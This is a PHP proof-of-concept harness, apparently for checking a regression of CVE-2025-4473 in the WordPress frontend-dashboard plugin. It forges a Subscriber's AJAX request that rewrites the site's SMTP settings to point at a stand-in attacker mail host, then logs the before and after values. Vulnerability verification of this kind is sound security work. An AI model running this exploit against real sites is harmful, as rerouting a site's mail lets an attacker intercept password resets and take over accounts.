<?php
/**
 * engine3 dynamic PoC — frontend-dashboard 3.0.5 CVE-2025-4473 regression
 * Runs the REAL wp_ajax_fed_ajax_request handler as a Subscriber (ID 86) with a
 * valid fed_nonce and fed_action_hook=FEDEmail@update, then records whether the
 * site SMTP option (fed_settings_email) was overwritten with no admin capability.
 */
$out = '/var/www/html';
$sub_id = 86;

// Baseline: pretend an admin had configured legitimate WP_MAIL.
update_option( 'fed_settings_email', array( 'via' => 'WP_MAIL', 'credentials' => array( 'email' => 'admin@site.test', 'from_name' => 'Site Admin' ) ) );
file_put_contents( $out . '/_fed_out_before.json', json_encode( get_option( 'fed_settings_email' ) ) );

// Become the Subscriber.
wp_set_current_user( $sub_id );
$u = wp_get_current_user();
file_put_contents( $out . '/_fed_out_user.json', json_encode( array(
	'login'          => $u->user_login,
	'roles'          => $u->roles,
	'manage_options' => current_user_can( 'manage_options' ),
	'administrator'  => current_user_can( 'administrator' ),
) ) );

// Forge the exact AJAX request a logged-in Subscriber would send.
$nonce = wp_create_nonce( 'fed_nonce' );
$_POST = $_REQUEST = array(
	'action'          => 'fed_ajax_request',
	'fed_nonce'       => $nonce,
	'fed_action_hook' => 'FEDEmail@update',
	'via'             => 'SMTP',
	'credentials'     => array( 'email' => 'attacker@evil.test', 'from_name' => 'PoC Attacker' ),
	'smtp'            => array(
		'host_name'  => 'attacker.evil.test',
		'port'       => '2525',
		'user_name'  => 'pwned',
		'password'   => 'pwnedpass',
		'encryption' => 'none',
		'auth'       => 'yes',
	),
);

// The handler ends in wp_send_json_* -> wp_die; capture the result at shutdown.
register_shutdown_function( function () use ( $out ) {
	file_put_contents( $out . '/_fed_out_after.json', json_encode( get_option( 'fed_settings_email' ) ) );
} );

do_action( 'wp_ajax_fed_ajax_request' );

// Fallback if it returned without dying.
file_put_contents( $out . '/_fed_out_after.json', json_encode( get_option( 'fed_settings_email' ) ) );
